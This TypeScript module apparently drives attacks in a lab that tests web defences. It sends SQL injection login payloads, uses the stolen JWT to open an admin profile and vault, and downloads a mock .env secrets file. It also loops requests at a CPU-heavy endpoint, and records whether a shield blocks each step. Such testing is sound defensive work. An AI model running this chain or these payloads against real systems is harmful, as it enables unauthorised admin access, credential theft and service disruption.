import type { Config } from '../config.js';
import type { L7Scenario, MixMode, Outcome } from '../types.js';

export type SqliProbeVerdict =
  | 'MISS'
  | 'SQL_ERR'
  | 'BYPASSED'
  | 'BLOCKED'
  | 'RATE_LIMITED'
  | 'IP_BANNED'
  | 'ERROR';

export interface SqliProbeRecord {
  index: number;
  label: string;
  username: string;
  status: number;
  verdict: SqliProbeVerdict;
  latency_ms: number;
  message?: string;
  rule_id?: string | null;
  blocked_by?: string | null;
}

export interface SqliProofResult {
  verdict: 'PROVEN_ADMIN_BYPASS' | 'BLOCKED_BY_SHIELD' | 'IP_BANNED' | 'INCONCLUSIVE';
  baseline_locked_401: boolean;
  baseline_status: number;
  probes: SqliProbeRecord[];
  profile_verified: boolean;
  vault_accessed: boolean;
  stolen_identity?: Record<string, unknown> | null;
  token_fingerprint?: string | null;
  database_summary?: Record<string, unknown> | null;
  mock_db_env?: Record<string, unknown> | null;
  downloaded_file?: {
    filename: string;
    content_type: string;
    bytes: number;
    content: string;
  } | null;
}

export const SQLI_VERIFICATION_PROBES = [
  { index: 1, label: 'numeric_or', username: '1 OR 1=1', password: 'probe_1_password' },
  { index: 2, label: 'dquote_hash', username: 'admin" #', password: 'probe_2_password' },
  { index: 3, label: 'squote_hash', username: "admin' #", password: 'probe_3_password' },
  { index: 4, label: 'union_3col', username: "' UNION SELECT 1,2,3 --", password: 'probe_4_password' },
  { index: 5, label: 'sqlite_dash_comment', username: "admin' --", password: 'probe_5_password' },
] as const;

export interface L7ProgressEvent {
  attempt: number;
  status: number;
  latency_ms: number;
  outcome: 'ALLOWED' | 'BLOCKED' | 'RATE_LIMITED' | 'IP_BANNED' | 'ERROR';
  rule_id?: string | null;
  blocked_by?: string | null;
  detail?: string;
}

export interface L7ExecutionRequest {
  scenario: L7Scenario;
  targetAppUrl: string;
  durationMs: number;
  parameters: Record<string, number>;
  campaignId?: string;
  mixMode?: MixMode;
  phaseIndex?: number;
  signal: AbortSignal;
  onProgress?: (event: L7ProgressEvent) => void;
}

export interface L7ExecutionResult {
  outcome: Outcome;
  summary: string;
  measurements: Record<string, unknown>;
  error?: string;
}

export type L7Runner = (request: L7ExecutionRequest) => Promise<L7ExecutionResult>;

function sleepAbortable(ms: number, signal: AbortSignal): Promise<void> {
  if (ms <= 0 || signal.aborted) return Promise.resolve();
  return new Promise(resolve => {
    const onAbort = () => {
      clearTimeout(timer);
      resolve();
    };
    const timer = setTimeout(() => {
      signal.removeEventListener('abort', onAbort);
      resolve();
    }, ms);
    timer.unref();
    signal.addEventListener('abort', onAbort, { once: true });
  });
}

function buildMixHeaders(req: L7ExecutionRequest): Record<string, string> {
  const headers: Record<string, string> = {};
  if (req.campaignId) headers['X-PBL4-Campaign-Id'] = req.campaignId;
  if (req.mixMode) headers['X-PBL4-Mix-Mode'] = req.mixMode;
  if (req.scenario) headers['X-PBL4-Scenario'] = req.scenario;
  if (req.phaseIndex !== undefined) headers['X-PBL4-Phase-Index'] = String(req.phaseIndex);
  return headers;
}

interface RawHttpResult {
  status: number;
  latency_ms: number;
  rule_id: string | null;
  blocked_by: string | null;
  body: Record<string, unknown> | null;
  errorMessage?: string;
}

function isIpBanResponse(status: number, body: Record<string, unknown> | null, blocked_by: string | null): boolean {
  return status === 403 && (body?.shield === 'L3_IP_BLOCKLIST_ACTIVE' || Boolean(blocked_by));
}

async function fetchJsonWithTiming(
  url: string,
  init: RequestInit,
  signal: AbortSignal,
): Promise<RawHttpResult> {
  const started = performance.now();
  const combined = AbortSignal.any([signal, AbortSignal.timeout(8000)]);
  try {
    const res = await fetch(url, { ...init, signal: combined });
    const latency_ms = Math.round(performance.now() - started);
    const rule_id = res.headers.get('x-l7-rule-id');
    const blocked_by = res.headers.get('x-l7-blocked-by');
    let body: Record<string, unknown> | null = null;
    try {
      const ct = res.headers.get('content-type') || '';
      if (ct.includes('application/json')) {
        body = (await res.json()) as Record<string, unknown>;
      } else {
        await res.text();
      }
    } catch {
      /* ignore body parse error */
    }
    return { status: res.status, latency_ms, rule_id, blocked_by, body };
  } catch (err) {
    const latency_ms = Math.round(performance.now() - started);
    const msg = err instanceof Error ? err.message : String(err);
    return { status: 0, latency_ms, rule_id: null, blocked_by: null, body: null, errorMessage: msg };
  }
}

async function sendL7Probe(
  baseUrl: string,
  scenario: L7Scenario,
  signal: AbortSignal,
  extraHeaders: Record<string, string> = {},
): Promise<L7ProgressEvent & { errorMessage?: string }> {
  const cleanBase = baseUrl.replace(/\/+$/, '');
  const url =
    scenario === 'L7_SQLI'
      ? `${cleanBase}/api/auth/login`
      : `${cleanBase}/api/reports/analytics?iterations=80000`;

  const init: RequestInit =
    scenario === 'L7_SQLI'
      ? {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            Accept: 'application/json',
            'User-Agent': 'PBL4-Attacker-L7/1.0',
            ...extraHeaders,
          },
          body: JSON.stringify({
            username: "admin' --",
            password: 'random_password_bypass_attempt',
          }),
        }
      : {
          method: 'GET',
          headers: {
            Accept: 'application/json',
            'User-Agent': 'PBL4-Attacker-L7/1.0',
            ...extraHeaders,
          },
        };

  const { status, latency_ms, rule_id, blocked_by, body, errorMessage } = await fetchJsonWithTiming(
    url,
    init,
    signal,
  );

  if (status === 0) {
    return {
      attempt: 0,
      status: 0,
      latency_ms,
      outcome: 'ERROR',
      detail: errorMessage || 'Network error',
      errorMessage,
    };
  }

  if (isIpBanResponse(status, body, blocked_by)) {
    return {
      attempt: 0,
      status: 403,
      latency_ms,
      outcome: 'IP_BANNED',
      rule_id: rule_id || String(body?.rule_id || 'L7-IP-BAN'),
      blocked_by: blocked_by || 'L3_IP_BLOCKLIST_ACTIVE',
      detail: String(body?.reason || body?.message || 'Blocked by L7 IP Blocklist'),
    };
  }

  if (status === 429) {
    return {
      attempt: 0,
      status: 429,
      latency_ms,
      outcome: 'RATE_LIMITED',
      rule_id: rule_id || 'L7-DOS-001',
      blocked_by: blocked_by || String(body?.shield || 'L3_RATE_LIMIT_ACTIVE'),
      detail: String(body?.message || 'Rate limited (429)'),
    };
  }

  if (status === 401 || status === 400 || status === 403) {
    return {
      attempt: 0,
      status,
      latency_ms,
      outcome: 'BLOCKED',
      rule_id: rule_id || (scenario === 'L7_SQLI' ? 'L7-SQLI-001' : null),
      blocked_by,
      detail: String(body?.message || `HTTP ${status}`),
    };
  }

  if (status >= 200 && status < 300) {
    return {
      attempt: 0,
      status,
      latency_ms,
      outcome: 'ALLOWED',
      rule_id,
      blocked_by,
      detail:
        scenario === 'L7_SQLI'
          ? body?.access_token
            ? 'SQLi auth bypass succeeded (JWT issued)'
            : 'HTTP 200 OK'
          : `CPU analytics load=${String(body?.server_load || 'HIGH')}`,
    };
  }

  return {
    attempt: 0,
    status,
    latency_ms,
    outcome: 'ERROR',
    detail: `Unexpected HTTP ${status}`,
  };
}

async function runSqliVerificationChain(req: L7ExecutionRequest): Promise<L7ExecutionResult> {
  const cleanBase = req.targetAppUrl.replace(/\/+$/, '');
  const intervalMs = Math.max(100, Math.min(5000, Number(req.parameters.interval_ms ?? 400)));
  const startTime = Date.now();
  const mixHeaders = buildMixHeaders(req);
  const baseHeaders: Record<string, string> = {
    Accept: 'application/json',
    'User-Agent': 'PBL4-Attacker-L7/1.0',
    ...mixHeaders,
  };

  let sent = 0;
  let allowed = 0;
  let blocked401 = 0;
  let rateLimited429 = 0;
  let ipBanned403 = 0;
  let errors = 0;
  let lastError: string | undefined;
  const latencies: number[] = [];

  const probes: SqliProbeRecord[] = [];
  let baseline_locked_401 = false;
  let baseline_status = 0;
  let profile_verified = false;
  let vault_accessed = false;
  let stolen_identity: Record<string, unknown> | null = null;
  let token_fingerprint: string | null = null;
  let database_summary: Record<string, unknown> | null = null;
  let mock_db_env: Record<string, unknown> | null = null;
  let downloaded_file: SqliProofResult['downloaded_file'] = null;
  let stolenToken: string | null = null;
  let ipBanned = false;

  const buildMeasurements = (verdict: SqliProofResult['verdict']): Record<string, unknown> => {
    const avgLatency = latencies.length
      ? Math.round(latencies.reduce((s, v) => s + v, 0) / latencies.length)
      : 0;
    const maxLatency = latencies.length ? Math.max(...latencies) : 0;
    const sqli_proof: SqliProofResult = {
      verdict,
      baseline_locked_401,
      baseline_status,
      probes,
      profile_verified,
      vault_accessed,
      stolen_identity,
      token_fingerprint,
      database_summary,
      mock_db_env,
      downloaded_file,
    };
    return {
      scenario: req.scenario,
      target_url: req.targetAppUrl,
      sent,
      allowed,
      blocked_401_400: blocked401,
      rate_limited_429: rateLimited429,
      ip_banned_403: ipBanned403,
      errors,
      avg_latency_ms: avgLatency,
      max_latency_ms: maxLatency,
      sqli_proof,
    };
  };

  // Step 0: GET /api/admin/vault (no Authorization header)
  const step0 = await fetchJsonWithTiming(
    `${cleanBase}/api/admin/vault`,
    { method: 'GET', headers: baseHeaders },
    req.signal,
  );
  baseline_status = step0.status;
  baseline_locked_401 = step0.status === 401;
  latencies.push(step0.latency_ms);

  if (isIpBanResponse(step0.status, step0.body, step0.blocked_by)) {
    ipBanned = true;
    ipBanned403 += 1;
    req.onProgress?.({
      attempt: 0,
      status: 403,
      latency_ms: step0.latency_ms,
      outcome: 'IP_BANNED',
      rule_id: step0.rule_id || String(step0.body?.rule_id || 'L7-IP-BAN'),
      blocked_by: step0.blocked_by || 'L3_IP_BLOCKLIST_ACTIVE',
      detail: `Step 0 baseline vault blocked by IP ban: ${String(step0.body?.reason || step0.body?.message || 'HTTP 403')}`,
    });
    return {
      outcome: 'BLOCKED',
      summary: 'L7_SQLI blocked at Step 0 (IP banned)',
      measurements: buildMeasurements('IP_BANNED'),
    };
  }

  if (step0.status === 0) {
    errors += 1;
    lastError = step0.errorMessage || 'Target unreachable';
    req.onProgress?.({
      attempt: 0,
      status: 0,
      latency_ms: step0.latency_ms,
      outcome: 'ERROR',
      detail: `Step 0 baseline vault error: ${lastError}`,
    });
    return {
      outcome: 'INCONCLUSIVE',
      summary: 'L7_SQLI failed to reach target at Step 0',
      measurements: buildMeasurements('INCONCLUSIVE'),
      error: lastError,
    };
  }

  req.onProgress?.({
    attempt: 0,
    status: step0.status,
    latency_ms: step0.latency_ms,
    outcome: step0.status === 401 ? 'BLOCKED' : step0.status >= 200 && step0.status < 300 ? 'ALLOWED' : 'ERROR',
    rule_id: step0.rule_id,
    blocked_by: step0.blocked_by,
    detail: `Step 0 baseline /api/admin/vault -> HTTP ${step0.status}${baseline_locked_401 ? ' (LOCKED 401)' : ''}`,
  });

  // Probes 1–5
  for (let i = 0; i < SQLI_VERIFICATION_PROBES.length; i++) {
    if (req.signal.aborted) break;
    if (i > 0) {
      await sleepAbortable(intervalMs, req.signal);
      if (req.signal.aborted) break;
    }

    const probeDef = SQLI_VERIFICATION_PROBES[i]!;
    const res = await fetchJsonWithTiming(
      `${cleanBase}/api/auth/login`,
      {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          ...baseHeaders,
        },
        body: JSON.stringify({
          username: probeDef.username,
          password: probeDef.password,
        }),
      },
      req.signal,
    );

    if (req.signal.aborted && res.status === 0) break;

    sent += 1;
    latencies.push(res.latency_ms);
    const msg = String(res.body?.message || res.body?.reason || res.errorMessage || `HTTP ${res.status}`);

    let verdict: SqliProbeVerdict;
    let progressOutcome: L7ProgressEvent['outcome'];
    let ruleId = res.rule_id;
    let blockedBy = res.blocked_by;

    if (isIpBanResponse(res.status, res.body, res.blocked_by)) {
      verdict = 'IP_BANNED';
      progressOutcome = 'IP_BANNED';
      ruleId = ruleId || String(res.body?.rule_id || 'L7-IP-BAN');
      blockedBy = blockedBy || 'L3_IP_BLOCKLIST_ACTIVE';
      ipBanned403 += 1;
      ipBanned = true;
    } else if (res.status === 429) {
      verdict = 'RATE_LIMITED';
      progressOutcome = 'RATE_LIMITED';
      ruleId = ruleId || 'L7-DOS-001';
      blockedBy = blockedBy || String(res.body?.shield || 'L3_RATE_LIMIT_ACTIVE');
      rateLimited429 += 1;
    } else if (res.status === 200 && res.body?.access_token) {
      verdict = 'BYPASSED';
      progressOutcome = 'ALLOWED';
      stolenToken = String(res.body.access_token);
      allowed += 1;
    } else if (res.status === 401 && /lỗi cú pháp|syntax/i.test(msg)) {
      verdict = 'SQL_ERR';
      progressOutcome = 'BLOCKED';
      blocked401 += 1;
    } else if (res.status === 401) {
      verdict = probeDef.index <= 2 ? 'MISS' : 'BLOCKED';
      progressOutcome = 'BLOCKED';
      ruleId = ruleId || (verdict === 'BLOCKED' ? 'L7-SQLI-001' : null);
      blocked401 += 1;
    } else {
      verdict = 'ERROR';
      progressOutcome = 'ERROR';
      errors += 1;
      lastError = msg;
    }

    probes.push({
      index: probeDef.index,
      label: probeDef.label,
      username: probeDef.username,
      status: res.status,
      verdict,
      latency_ms: res.latency_ms,
      message: msg,
      rule_id: ruleId,
      blocked_by: blockedBy,
    });

    req.onProgress?.({
      attempt: sent,
      status: res.status,
      latency_ms: res.latency_ms,
      outcome: progressOutcome,
      rule_id: ruleId,
      blocked_by: blockedBy,
      detail: `Probe #${probeDef.index} (${probeDef.label}) -> ${verdict} (${res.status})`,
    });

    if (verdict === 'IP_BANNED' || verdict === 'BYPASSED') {
      break;
    }
  }

  // Step 6: GET /api/auth/profile with stolen token
  if (stolenToken && !req.signal.aborted && !ipBanned) {
    const authHeaders = {
      ...baseHeaders,
      Authorization: `Bearer ${stolenToken}`,
    };
    const step6 = await fetchJsonWithTiming(
      `${cleanBase}/api/auth/profile`,
      { method: 'GET', headers: authHeaders },
      req.signal,
    );
    latencies.push(step6.latency_ms);
    const userObj = step6.body?.user as Record<string, unknown> | undefined;
    profile_verified = step6.status === 200 && userObj?.role === 'admin';
    if (isIpBanResponse(step6.status, step6.body, step6.blocked_by)) {
      ipBanned = true;
      ipBanned403 += 1;
    }
    req.onProgress?.({
      attempt: sent,
      status: step6.status,
      latency_ms: step6.latency_ms,
      outcome: isIpBanResponse(step6.status, step6.body, step6.blocked_by)
        ? 'IP_BANNED'
        : profile_verified
          ? 'ALLOWED'
          : 'ERROR',
      rule_id: step6.rule_id,
      blocked_by: step6.blocked_by,
      detail: `Step 6 /api/auth/profile -> HTTP ${step6.status}${profile_verified ? ' (admin verified)' : ''}`,
    });

    // Step 7: GET /api/admin/vault with stolen token
    if (!req.signal.aborted && !ipBanned) {
      const step7 = await fetchJsonWithTiming(
        `${cleanBase}/api/admin/vault`,
        { method: 'GET', headers: authHeaders },
        req.signal,
      );
      latencies.push(step7.latency_ms);
      if (isIpBanResponse(step7.status, step7.body, step7.blocked_by)) {
        ipBanned = true;
        ipBanned403 += 1;
      } else if (step7.status === 200 && step7.body?.status === 'success') {
        vault_accessed = true;
        const verifiedSession = step7.body.verified_session as Record<string, unknown> | undefined;
        if (verifiedSession && typeof verifiedSession === 'object') {
          stolen_identity = verifiedSession;
          if (typeof verifiedSession.token_fingerprint === 'string') {
            token_fingerprint = verifiedSession.token_fingerprint;
          }
        }
        if (typeof step7.body.token_fingerprint === 'string') {
          token_fingerprint = step7.body.token_fingerprint;
        }
        if (step7.body.database && typeof step7.body.database === 'object') {
          database_summary = step7.body.database as Record<string, unknown>;
        }
        if (step7.body.mock_db_env && typeof step7.body.mock_db_env === 'object') {
          mock_db_env = step7.body.mock_db_env as Record<string, unknown>;
        }
      }
      req.onProgress?.({
        attempt: sent,
        status: step7.status,
        latency_ms: step7.latency_ms,
        outcome: isIpBanResponse(step7.status, step7.body, step7.blocked_by)
          ? 'IP_BANNED'
          : vault_accessed
            ? 'ALLOWED'
            : 'BLOCKED',
        rule_id: step7.rule_id,
        blocked_by: step7.blocked_by,
        detail: `Step 7 /api/admin/vault -> HTTP ${step7.status}${vault_accessed ? ' (VAULT ACCESSED)' : ''}`,
      });

      // Step 7b: Download actual mock .env file artifact (backward-compat on 404)
      if (vault_accessed && !req.signal.aborted && !ipBanned) {
        const started7b = performance.now();
        const combined7b = AbortSignal.any([req.signal, AbortSignal.timeout(8000)]);
        try {
          const res7b = await fetch(`${cleanBase}/api/admin/vault/env-file`, {
            method: 'GET',
            headers: authHeaders,
            signal: combined7b,
          });
          const latency7b = Math.round(performance.now() - started7b);
          latencies.push(latency7b);
          if (res7b.status === 200) {
            const text = await res7b.text();
            const disp = res7b.headers.get('content-disposition') || '';
            const fnMatch = disp.match(/filename="?([^";]+)"?/i);
            const filename = fnMatch?.[1]?.trim() || 'lab-db-mock.env';
            const content_type = res7b.headers.get('content-type') || 'text/plain';
            const bytes = Buffer.byteLength(text, 'utf8');
            downloaded_file = { filename, content_type, bytes, content: text };
            req.onProgress?.({
              attempt: sent,
              status: 200,
              latency_ms: latency7b,
              outcome: 'ALLOWED',
              rule_id: res7b.headers.get('x-l7-rule-id'),
              blocked_by: res7b.headers.get('x-l7-blocked-by'),
              detail: `[Step 7b] GET /api/admin/vault/env-file -> HTTP 200 (${filename} downloaded, ${bytes} bytes)`,
            });
          } else if (res7b.status !== 404) {
            await res7b.text().catch(() => '');
            req.onProgress?.({
              attempt: sent,
              status: res7b.status,
              latency_ms: latency7b,
              outcome: res7b.status === 403 ? 'IP_BANNED' : 'ERROR',
              detail: `[Step 7b] GET /api/admin/vault/env-file -> HTTP ${res7b.status}`,
            });
          } else {
            await res7b.text().catch(() => '');
          }
        } catch (err) {
          const latency7b = Math.round(performance.now() - started7b);
          req.onProgress?.({
            attempt: sent,
            status: 0,
            latency_ms: latency7b,
            outcome: 'ERROR',
            detail: `[Step 7b] env-file fetch error: ${err instanceof Error ? err.message : String(err)}`,
          });
        }
      }
    }
  }

  // Optional continuation when durationMs > 0 (Mix mode or custom duration)
  if (req.durationMs > 0 && !req.signal.aborted && !ipBanned) {
    const deadline = startTime + req.durationMs;
    while (!req.signal.aborted && !ipBanned && Date.now() < deadline) {
      const remaining = deadline - Date.now();
      if (remaining <= 0) break;
      await sleepAbortable(Math.min(intervalMs, remaining), req.signal);
      if (req.signal.aborted) break;

      const probe = await sendL7Probe(req.targetAppUrl, 'L7_SQLI', req.signal, mixHeaders);
      if (req.signal.aborted && probe.status === 0) break;

      sent += 1;
      probe.attempt = sent;
      latencies.push(probe.latency_ms);

      if (probe.outcome === 'ALLOWED') allowed += 1;
      else if (probe.outcome === 'BLOCKED') blocked401 += 1;
      else if (probe.outcome === 'RATE_LIMITED') rateLimited429 += 1;
      else if (probe.outcome === 'IP_BANNED') {
        ipBanned403 += 1;
        ipBanned = true;
      } else {
        errors += 1;
        lastError = probe.errorMessage || probe.detail;
      }

      req.onProgress?.(probe);
    }
  }

  let proofVerdict: SqliProofResult['verdict'];
  if (ipBanned) {
    proofVerdict = 'IP_BANNED';
  } else if (stolenToken && (profile_verified || vault_accessed)) {
    proofVerdict = 'PROVEN_ADMIN_BYPASS';
  } else if (probes.length > 0 && probes.every(p => p.verdict === 'BLOCKED' || p.verdict === 'RATE_LIMITED')) {
    proofVerdict = 'BLOCKED_BY_SHIELD';
  } else if (probes.length > 0 && !stolenToken && blocked401 + rateLimited429 > 0 && errors === 0 && !probes.some(p => p.verdict === 'SQL_ERR')) {
    proofVerdict = 'BLOCKED_BY_SHIELD';
  } else {
    proofVerdict = 'INCONCLUSIVE';
  }

  const outcome: Outcome =
    proofVerdict === 'BLOCKED_BY_SHIELD' || proofVerdict === 'IP_BANNED'
      ? 'BLOCKED'
      : proofVerdict === 'PROVEN_ADMIN_BYPASS'
        ? 'OBSERVED'
        : 'INCONCLUSIVE';

  const measurements = buildMeasurements(proofVerdict);
  const blockedTotal = blocked401 + rateLimited429 + ipBanned403;
  const summary = `L7_SQLI ${proofVerdict} (${sent} req · allowed=${allowed} · blocked=${blockedTotal} · vault=${vault_accessed ? 'OPEN' : 'LOCKED'})`;

  if (sent > 0 && errors === sent && !req.signal.aborted) {
    return {
      outcome: 'INCONCLUSIVE',
      summary: `L7_SQLI failed (${errors}/${sent} errors)`,
      measurements,
      error: lastError || 'All L7 requests failed',
    };
  }

  return { outcome, summary, measurements };
}

export function createDefaultL7Runner(_config: Config, _graceMs = 3000): L7Runner {
  return async (req: L7ExecutionRequest): Promise<L7ExecutionResult> => {
    if (req.scenario === 'L7_SQLI') {
      return runSqliVerificationChain(req);
    }

    const intervalMs = Math.max(100, Math.min(5000, Number(req.parameters.interval_ms ?? 500)));
    const deadline = Date.now() + Math.max(500, req.durationMs);
    const mixHeaders = buildMixHeaders(req);

    let sent = 0;
    let allowed = 0;
    let blocked401 = 0;
    let rateLimited429 = 0;
    let ipBanned403 = 0;
    let errors = 0;
    let lastError: string | undefined;
    const latencies: number[] = [];

    while (!req.signal.aborted && (sent === 0 || Date.now() < deadline)) {
      const probe = await sendL7Probe(req.targetAppUrl, req.scenario, req.signal, mixHeaders);
      if (req.signal.aborted && probe.status === 0) break;

      sent += 1;
      probe.attempt = sent;
      latencies.push(probe.latency_ms);

      if (probe.outcome === 'ALLOWED') allowed += 1;
      else if (probe.outcome === 'BLOCKED') blocked401 += 1;
      else if (probe.outcome === 'RATE_LIMITED') rateLimited429 += 1;
      else if (probe.outcome === 'IP_BANNED') ipBanned403 += 1;
      else {
        errors += 1;
        lastError = probe.errorMessage || probe.detail;
      }

      req.onProgress?.(probe);

      if (req.signal.aborted) break;
      const remaining = deadline - Date.now();
      if (remaining <= 0) break;
      await sleepAbortable(Math.min(intervalMs, remaining), req.signal);
    }

    const blocked = blocked401 + rateLimited429 + ipBanned403;
    const avgLatency = latencies.length
      ? Math.round(latencies.reduce((s, v) => s + v, 0) / latencies.length)
      : 0;
    const maxLatency = latencies.length ? Math.max(...latencies) : 0;

    const measurements: Record<string, unknown> = {
      scenario: req.scenario,
      target_url: req.targetAppUrl,
      sent,
      allowed,
      blocked_401_400: blocked401,
      rate_limited_429: rateLimited429,
      ip_banned_403: ipBanned403,
      errors,
      avg_latency_ms: avgLatency,
      max_latency_ms: maxLatency,
    };

    if (sent === 0 && errors > 0) {
      return {
        outcome: 'INCONCLUSIVE',
        summary: `${req.scenario} failed to reach target`,
        measurements,
        error: lastError || 'Target unreachable',
      };
    }

    if (sent > 0 && errors === sent && !req.signal.aborted) {
      return {
        outcome: 'INCONCLUSIVE',
        summary: `${req.scenario} failed (${errors}/${sent} errors)`,
        measurements,
        error: lastError || 'All L7 requests failed',
      };
    }

    const outcome: Outcome =
      blocked > 0 && allowed === 0
        ? 'BLOCKED'
        : sent === 0
          ? 'INCONCLUSIVE'
          : 'OBSERVED';

    return {
      outcome,
      summary: `${req.scenario} completed (${sent} req · allowed=${allowed} · blocked=${blocked} · avg=${avgLatency}ms)`,
      measurements,
    };
  };
}
